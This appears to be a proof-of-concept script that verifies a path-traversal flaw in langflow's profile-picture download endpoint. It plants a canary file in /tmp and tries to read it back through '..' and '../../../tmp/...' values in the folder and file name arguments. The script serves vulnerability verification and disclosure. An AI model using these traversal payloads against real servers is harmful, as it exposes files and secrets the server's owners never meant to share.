"""Exercise the profile-picture endpoint with a traversal payload.

`folder_name` is joined into the storage path and `file_name` is appended
without a containment check, so the endpoint can read outside the storage
root. The canary lives in /tmp; the endpoint is called directly to avoid
booting the full langflow server.
"""
import asyncio
from pathlib import Path
from types import SimpleNamespace

from langflow.api.v1 import files
from langflow.services.storage.local import LocalStorageService


class SettingsService:
    settings = SimpleNamespace(config_dir="/tmp/langflow_poc_config")


async def main() -> None:
    canary = Path("/tmp/langflow_poc_canary.txt")
    canary.write_text("CANARY-READ-VIA-TRAVERSAL", encoding="utf-8")
    # The kernel must be able to traverse the intermediate path.
    Path("/tmp/langflow_poc_config/profile_pictures").mkdir(parents=True, exist_ok=True)

    service = LocalStorageService(SimpleNamespace(), SettingsService())
    files.get_storage_service = lambda: service  # type: ignore[assignment]

    response = await files.download_profile_picture(
        folder_name="..",
        file_name="../../../tmp/langflow_poc_canary.txt",
        storage_service=service,
    )
    body = b"".join([chunk async for chunk in response.body_iterator])

    if b"CANARY-READ-VIA-TRAVERSAL" in body:
        print("VULNERABLE: profile-picture endpoint read outside the storage root")
        print("  body:", body.decode(errors="replace")[:80])
    else:
        print("NOT VULNERABLE:", body[:80])


if __name__ == "__main__":
    asyncio.run(main())
